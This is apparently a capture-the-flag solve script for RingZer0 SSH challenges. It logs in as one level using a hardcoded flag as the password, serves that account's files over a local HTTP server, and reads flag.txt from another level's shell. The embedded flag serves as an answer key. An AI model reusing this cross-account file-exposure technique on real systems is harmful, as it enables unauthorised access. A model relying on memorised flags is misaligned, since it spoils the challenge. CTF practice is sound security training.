#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")
LEVEL4_PASS = "FLAG-s9wXyc9WKx1X6N9G68fCR0M78sx09D3j"


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def connect(port, user, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=port,
        username=user,
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    return client, chan


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    transcript = [f"NONCE={nonce}\n"]

    l4_client, l4 = connect(10221, "level4", LEVEL4_PASS)
    transcript.append("===== LEVEL4 SERVER =====\n")
    transcript.append(read_some(l4, 4.5))
    server_cmd = "python -m SimpleHTTPServer"
    l4.send(server_cmd + "\n")
    transcript.append(f"\n$ {server_cmd}\n")
    transcript.append(read_some(l4, 2.0))

    l1_client, l1 = connect(10218, "level1", "level1")
    transcript.append("\n===== LEVEL1 FETCH =====\n")
    transcript.append(read_some(l1, 2.0))
    l1.send("bash\n")
    transcript.append("\n$ bash\n")
    transcript.append(read_some(l1, 0.8))
    py = (
        "python3 - <<'PY' >&2\n"
        "import urllib.request\n"
        f"print('NONCE_ECHO={nonce}')\n"
        "print(urllib.request.urlopen('http://127.0.0.1:8000/flag.txt', timeout=5).read().decode())\n"
        "PY\n"
    )
    l1.send(py)
    transcript.append("\n$ <level1 python fetch>\n")
    transcript.append(read_some(l1, 6.0))
    l1.send("exit\n")
    transcript.append(read_some(l1, 0.5))
    l1.close()
    l1_client.close()

    l4.close()
    l4_client.close()

    text = "".join(transcript)
    sys.stdout.write(text)
    flags = FLAG_RE.findall(text)
    if not flags:
        print("NO_FLAG")
        return 1
    print(f"LEVEL4_FLAG={flags[-1]}")
    print(f"NONCE_FINAL={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
